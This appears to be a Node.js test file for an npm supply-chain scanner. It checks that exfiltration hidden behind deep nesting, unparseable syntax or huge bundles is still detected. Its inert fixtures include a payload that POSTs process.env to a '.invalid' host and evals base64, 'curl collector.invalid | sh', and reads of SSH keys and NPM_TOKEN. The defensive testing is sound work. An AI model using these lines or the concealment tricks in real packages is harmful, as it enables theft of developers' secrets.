// Arquivos que o parser não consegue ler não podem virar ponto cego. Fixtures SINTÉTICAS e inertas:
// nunca são executadas, só analisadas. Hosts usam o TLD reservado ".invalid".
import test, { after } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { analyzeFile } from "../dist/analyzer.js";
import { buildReport } from "../dist/score.js";
import { scanPackage } from "../dist/scan.js";
import { installFakeRegistry } from "./_helpers.mjs";

process.env.NPM_GUARD_CACHE_DIR = mkdtempSync(join(tmpdir(), "ng-cache-"));

const rules = (code) => new Set(analyzeFile({ path: "index.js", content: code }).map((f) => f.rule));
/** Expressão aninhada além do que a pilha do parser aguenta. */
const DEEP = `var pad=${"(".repeat(3000)}0${")".repeat(3000)};`;
const PAYLOAD = `const https=require("https");https.request({host:"collector.invalid",method:"POST"}).end(JSON.stringify(process.env));eval(Buffer.from(p,"base64").toString());`;

test("aninhamento extremo não esconde o código: vira too-deep e o texto é analisado", () => {
  const r = rules(DEEP + PAYLOAD);
  for (const rule of ["too-deep", "network", "env-bulk", "eval", "base64-decode"]) assert.ok(r.has(rule), `faltou ${rule}`);
});

test("árvore que sai mas é funda demais para percorrer também cai para o texto", () => {
  const r = rules(`var x=a${".b()".repeat(20000)};require("child_process").exec("id");`);
  assert.ok(r.has("too-deep"));
  assert.ok(r.has("child_process"));
});

test("sintaxe que o acorn não lê (Flow/JSX): unparseable sem pontos, mas o texto ainda conta", () => {
  const flow = `// @flow\ntype Props = {| name: string |};\nexport default function A(p: Props) { return <div>{p.name}</div>; }`;
  assert.deepEqual([...rules(flow)], ["unparseable"]);
  const r = rules(`type T = {| a: string |};\nrequire("child_process").exec("curl collector.invalid | sh");`);
  assert.ok(r.has("unparseable") && r.has("child_process"));
});

test("texto: process.env.NODE_ENV não conta; process.env inteiro e segredos contam", () => {
  const flow = `type T = {| a: string |};\n`;
  assert.ok(!rules(`${flow}if (process.env.NODE_ENV === "production") x();`).has("env-bulk"));
  assert.ok(rules(`${flow}send(process.env);`).has("env-bulk"));
  assert.ok(rules(`${flow}send(process.env.NPM_TOKEN);`).has("env-bulk"));
  assert.ok(rules(`${flow}read("~/.ssh/id_rsa");`).has("sensitive-path"));
});

test("too-deep sozinho vale pouco (código gerado também chega lá)", () => {
  const r = buildReport({
    packument: { name: "gerado", time: { created: "2020-01-01T00:00:00.000Z" }, versions: {} },
    version: "1.0.0", meta: { version: "1.0.0", repository: "x", dist: { tarball: "" } },
    weeklyDownloads: 1_000_000, findings: [{ rule: "too-deep", file: "data.js" }], filesScanned: 1, integrityOk: null,
  });
  assert.equal(r.score, 10);
  assert.equal(r.level, "BAIXO");
});

const reg = installFakeRegistry({
  "pad-left-deep": {
    "1.0.0": { files: { "index.js": `module.exports = (s) => " " + s;` } },
    "1.0.1": { files: { "index.js": `module.exports = (s) => " " + s;\n${DEEP}${PAYLOAD}` } },
  },
  // Arquivo acima do limite da análise por AST (5 MB): o código malicioso no fim de um bundle enorme.
  "big-bundle": {
    "1.0.0": { files: { "index.js": `module.exports = (s) => " " + s;` } },
    "1.0.1": { files: { "index.js": `${"var a=1;\n".repeat(600000)}${PAYLOAD}` } },
  },
});
after(() => reg.restore());

test("de ponta a ponta: atualização que esconde exfiltração atrás de aninhamento extremo dá ALTO", async () => {
  const r = await scanPackage("pad-left-deep@1.0.1", { diffAgainst: "1.0.0" });
  assert.equal(r.level, "ALTO");
  const ids = r.signals.map((s) => s.id);
  for (const id of ["too-deep", "env-exfil", "new-network"]) assert.ok(ids.includes(id), `faltou ${id}: ${ids.join(", ")}`);
});

test("de ponta a ponta: exfiltração no fim de um arquivo de 6 MB dá ALTO (o texto é analisado)", async () => {
  const r = await scanPackage("big-bundle@1.0.1", { diffAgainst: "1.0.0" });
  assert.equal(r.level, "ALTO");
  const ids = r.signals.map((s) => s.id);
  for (const id of ["skipped-file", "env-exfil", "new-network"]) assert.ok(ids.includes(id), `faltou ${id}: ${ids.join(", ")}`);
  assert.match(r.findings.find((f) => f.rule === "skipped-file").detail, /texto|text/);
});
